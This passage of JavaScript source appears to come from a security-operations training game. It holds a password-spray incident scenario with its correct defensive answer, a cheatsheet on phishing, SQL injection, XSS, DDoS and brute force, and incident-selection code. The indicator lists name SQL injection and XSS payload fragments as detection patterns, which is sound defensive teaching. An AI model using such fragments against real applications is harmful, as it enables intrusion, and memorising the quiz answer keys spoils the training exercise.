    id: 'brute-adv-1',
    difficulty: 'Advanced',
    attackType: 'BruteForce',
    targetNode: 'mailRelay',
    severity: 'CRITICAL',
    title: 'Legacy IMAP / SMTP Basic-Auth Spray Bypassing Modern Conditional Access',
    logPayload: [
      '2026-12-02T11:57:31Z MAIL-MX [LEGACY-AUTH] Protocol=IMAP4/PLAIN & SMTP-AUTH',
      '4,900 password attempts from botnet targeting executives via /autodiscover & port 993',
      'Warning: Legacy Basic Auth bypasses web SSO Conditional Access & MFA prompts!',
      '1 executive mailbox accessed: VP-Strategy@cybershield.local',
    ].join('\n'),
    indicators: [
      'Attackers targeting legacy IMAP4/SMTP Basic Auth protocols that do not support MFA',
      'Modern web SSO Conditional Access policies completely bypassed by legacy protocol',
      'Executive mailbox already accessed via legacy basic authentication',
    ],
    optionIds: [
      'DISABLE_LEGACY_AUTH',
      'ACTIVATE_SYN_SCRUBBING',
      'PARAMETERIZE_SQL_QUERY',
      'ENABLE_CSP_SANITIZATION',
    ],
    correctActionId: 'DISABLE_LEGACY_AUTH',
    aiExplanation:
      'Even with MFA enabled on SSO web logins, legacy protocols (IMAP, POP3, legacy SMTP AUTH) bypass MFA entirely. Disabling legacy Basic Auth endpoints across the mail relay immediately cuts off the attacker vector.',
    mitigationTip:
      'Retire Basic Authentication (IMAP/POP/SMTP AUTH) organization-wide in favor of Modern Auth (OAuth2 + MFA) and revoke compromised mailbox sessions.',
    hint: 'Look closely at WHY MFA didn’t trigger on IMAP4/SMTP-AUTH: legacy Basic Auth!',
  },
];

export const CHEATSHEET_CATALOG = [
  {
    attackType: 'Phishing',
    tagline: 'Social Engineering, Spoofed Identity & AiTM Credential Theft',
    severityRange: 'MEDIUM – CRITICAL',
    primaryTargets: ['mailRelay', 'authGateway'],
    howItWorks:
      'Attackers impersonate trusted brands, executives, or OAuth apps to harvest credentials, execute macro payloads, or hijack active MFA session cookies via reverse-proxy (AiTM) kits.',
    keyIndicators: [
      'SPF, DKIM, or DMARC failures paired with lookalike/typosquatted sender domains',
      'Mismatched Display Name vs Reply-To / Return-Path headers',
      'Urgent financial, password expiry, or macro-enabled (.docm/.xlsm) lures',
      'Third-party OAuth apps requesting excessive scopes (`Mail.ReadWrite`, `offline_access`)',
      'Rapid session cookie replay from an offshore ASN right after MFA completion (AiTM)',
    ],
    primaryMitigations: [
      'Quarantine malicious emails across all mailboxes and block sender domains at Mail Relay',
      'Revoke compromised OAuth/session tokens and reset MFA immediately if a token was issued',
      'Deploy phishing-resistant FIDO2/WebAuthn passkeys and enforce DMARC `p=reject`',
    ],
    quickRule:
      'Email still in transit or mailbox -> Quarantine & Block Domain. Token/cookie already captured -> Revoke Tokens & Reset MFA.',
  },
  {
    attackType: 'SQLi',
    tagline: 'SQL Injection, Blind Timing Probes & Out-of-Band DB Takeover',
    severityRange: 'MEDIUM – CRITICAL',
    primaryTargets: ['coreDatabase', 'edgeFirewall'],
    howItWorks:
      'Untrusted user input is concatenated directly into SQL statements, allowing attackers to alter query structure (`UNION SELECT`, `OR 1=1`), infer data via `pg_sleep`, or invoke OS commands (`COPY TO PROGRAM`).',
    keyIndicators: [
      'Quotes, comment tokens (`--`, `/*`), or `UNION SELECT` clauses in query/body params',
      'Suspicious `5000ms` slow-query spikes calling `pg_sleep()` or `WAITFOR DELAY`',
      'Database errors or unexpectedly large row counts returned on single-record endpoints',
      'Stacked queries or outbound DNS/HTTP requests from database subnet IPs',
    ],
    primaryMitigations: [
      'Replace dynamic SQL concatenation with parameterized queries / prepared statements',
      'Use strict static allowlists for dynamic `ORDER BY` column names or sort directions',
      'If active DB command execution/exfiltration occurs, isolate DB egress & rotate vault secrets immediately',
    ],
    quickRule:
      'SQL syntax tampering -> Parameterize Queries & WAF Block. Active OS command/exfil from DB -> Isolate DB Egress & Rotate Secrets.',
  },
  {
    attackType: 'XSS',
    tagline: 'Reflected, Stored & DOM-Based Cross-Site Scripting',
    severityRange: 'MEDIUM – CRITICAL',
    primaryTargets: ['edgeFirewall', 'coreDatabase'],
    howItWorks:
      'Malicious HTML or JavaScript is reflected in HTTP responses, stored in database records, or injected via client-side DOM/prototype pollution to steal tokens or execute privileged actions in victims’ browsers.',
    keyIndicators: [
      'Unescaped `<script>`, `<svg onload=...>`, `<img onerror=...>` or `javascript:` URIs',
      'Missing `Content-Security-Policy` (CSP) or permissive `unsafe-inline` directives',
      'URL fragments mutating `__proto__` or rendering unencoded user fields inside `innerHTML`',
      'Unexpected client-side calls to external drop URLs or admin endpoints',
    ],
    primaryMitigations: [
      'Enforce strict CSP with nonces (no `unsafe-inline`) and context-aware output encoding',
      'When stored XSS or DOM hijacking has already hit live users, purge persisted payloads & invalidate session cookies',
      'Store sensitive auth tokens in `HttpOnly`, `Secure`, `SameSite` cookies rather than `localStorage`',
    ],
    quickRule:
      'Reflected/inline probe -> Strict CSP & Output Encoding. Stored/active compromise of user views -> Sanitize Stored DOM & Invalidate Cookies.',
  },
  {
    attackType: 'DDoS',
    tagline: 'Volumetric L3/L4 Floods & L7 Application Exhaustion',
    severityRange: 'MEDIUM – CRITICAL',
    primaryTargets: ['edgeFirewall', 'coreDatabase'],
    howItWorks:
      'Distributed botnets overwhelm network bandwidth (UDP amplification), exhaust firewall state tables (TCP SYN flood), or saturate CPU/database pools via L7 cache-busting & HTTP/2 Rapid Reset.',
    keyIndicators: [
      'Massive Gbps / Mpps spike from spoofed IPs or UDP amplification ports (123, 11211)',
      'Half-open TCP SYN queue near 100% exhaustion',
      'High-rate valid TLS requests hitting expensive routes (`/search`, `nocache=rand`) or flooding `RST_STREAM`',
      'Backend DB connection pool saturated while L4 bandwidth looks normal',
    ],
    primaryMitigations: [
      'L3/L4 SYN or UDP floods -> Activate upstream anycast SYN scrubbing & edge rate limiting',
      'L7 HTTP/2 Rapid Reset or cache-busting floods -> Trigger L7 WAF behavioral/proof-of-work challenges',
      'Protect uncached expensive API routes with edge caching rules and per-client concurrency limits',
    ],
    quickRule:
      'Network/SYN/UDP saturation -> Edge Rate-Limit & SYN Scrubbing. Valid TLS / HTTP L7 bot surge -> L7 WAF Proof-of-Work Challenge.',
  },
  {
    attackType: 'BruteForce',
    tagline: 'Dictionary Attacks, Credential Stuffing & Password Spraying',
    severityRange: 'MEDIUM – CRITICAL',
    primaryTargets: ['authGateway', 'mailRelay'],
    howItWorks:
      'Automated tools guess common passwords against single accounts, replay leaked username:password dumps (credential stuffing), spray one password across thousands of accounts, or abuse legacy Basic Auth protocols lacking MFA.',
    keyIndicators: [
      'High-velocity failed logins from one IP or automated scripting User-Agents (`python-requests`)',
      'High number of distinct breached credentials tested with 1–5% hit rate',
      'Low-and-slow attempts testing 1 password across hundreds of accounts to evade lockout',
      'Authentication attempts hitting legacy `IMAP4/PLAIN`, `POP3`, or `SMTP-AUTH` bypassing SSO',
    ],
    primaryMitigations: [
      'Enforce adaptive lockout, IP reputation blocking, and mandatory step-up MFA',
      'Screen passwords against known breach corpora and alert on impossible travel / Tor exits',
      'Disable legacy Basic Auth endpoints organization-wide so all access requires Modern Auth + MFA',
    ],
    quickRule:
      'Login floods/sprays/stuffing -> Adaptive Lockout, IP Block & Step-up MFA. IMAP/SMTP/XML-RPC Basic Auth abuse -> Disable Legacy Auth.',
  },
];

export function buildOptionsForIncident(incident) {
  return incident.optionIds
    .map((id) => DEFENSE_ACTIONS[id])
    .filter(Boolean)
    .map(({ id, label, category, description }) => ({
      id,
      label,
      category,
      description,
    }));
}

export function pickCuratedIncident({ difficulty = 'Beginner', usedIds = new Set(), preferredAttackType = null } = {}) {
  const safeDifficulty = DIFFICULTY_LEVELS.includes(difficulty) ? difficulty : 'Beginner';

  let candidates = CURATED_INCIDENTS.filter(
    (item) => item.difficulty === safeDifficulty && !usedIds.has(item.id)
  );

  if (preferredAttackType && ATTACK_TYPES.includes(preferredAttackType)) {
    const typed = candidates.filter((item) => item.attackType === preferredAttackType);
    if (typed.length > 0) {
      candidates = typed;
    }
  }

  if (candidates.length === 0 && preferredAttackType && ATTACK_TYPES.includes(preferredAttackType)) {
    candidates = CURATED_INCIDENTS.filter(
      (item) => item.attackType === preferredAttackType && !usedIds.has(item.id)
    );
    if (candidates.length === 0) {
      candidates = CURATED_INCIDENTS.filter((item) => item.attackType === preferredAttackType);
    }
  }

  if (candidates.length === 0) {
    candidates = CURATED_INCIDENTS.filter((item) => !usedIds.has(item.id));
  }

  if (candidates.length === 0) {
    candidates = CURATED_INCIDENTS;
  }

  const chosen = candidates[Math.floor(Math.random() * candidates.length)];
  const options = shuffleArray(buildOptionsForIncident(chosen));
  const correctAction = DEFENSE_ACTIONS[chosen.correctActionId];

  return {
    id: chosen.id,
    attackType: ATTACK_TYPES.includes(chosen.attackType) ? chosen.attackType : 'Phishing',
    targetNode: SOC_NODES.includes(chosen.targetNode) ? chosen.targetNode : 'edgeFirewall',
    severity: SEVERITY_LEVELS.includes(chosen.severity) ? chosen.severity : 'MEDIUM',
    title: chosen.title,
    logPayload: chosen.logPayload,
    indicators: [...chosen.indicators],
    options,
    correctActionId: chosen.correctActionId,
    correctActionLabel: correctAction?.label || chosen.correctActionId,
    aiExplanation: chosen.aiExplanation,
    mitigationTip: chosen.mitigationTip,
    hint: chosen.hint,
    aiSource: 'fallback-curated',
  };
}

export function shuffleArray(items) {
  const copy = [...items];
  for (let i = copy.length - 1; i > 0; i -= 1) {
    const j = Math.floor(Math.random() * (i + 1));
    [copy[i], copy[j]] = [copy[j], copy[i]];
  }
  return copy;
}
